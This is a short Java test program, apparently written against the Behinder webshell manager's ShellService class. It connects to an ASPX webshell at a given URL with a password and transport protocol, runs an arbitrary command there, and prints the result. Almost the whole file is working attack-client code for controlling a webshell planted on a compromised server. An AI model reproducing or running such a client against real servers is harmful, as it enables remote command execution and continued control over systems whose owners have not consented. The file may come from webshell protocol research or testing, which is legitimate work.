import net.rebeyond.behinder.core.ShellService;
import org.json.JSONObject;

/** aspx 原生协议 + 指定命令测试 */
public class WireAshx3 {
    public static void main(String[] a) throws Exception {
        JSONObject sh = new JSONObject();
        sh.put("url", a[0]);
        sh.put("type", "aspx");
        sh.put("password", a[1]);
        sh.put("transProtocolId", Integer.parseInt(a[2]));
        sh.put("id", 0);
        sh.put("headers", "");
        ShellService svc = new ShellService(sh);
        String cmd = a.length > 3 ? a[3] : "echo KESOK";
        String path = a.length > 4 ? a[4] : "C:/";
        try {
            JSONObject r = svc.runCmd(cmd, path);
            System.out.println("runCmd [" + cmd + "] status=" + r.optString("status")
                    + " msg=[" + r.optString("msg").trim().replace("\r", "") + "]");
        } catch (Throwable t) {
            System.out.println("runCmd ERR: " + t.getClass().getSimpleName() + " " + t.getMessage());
        }
    }
}
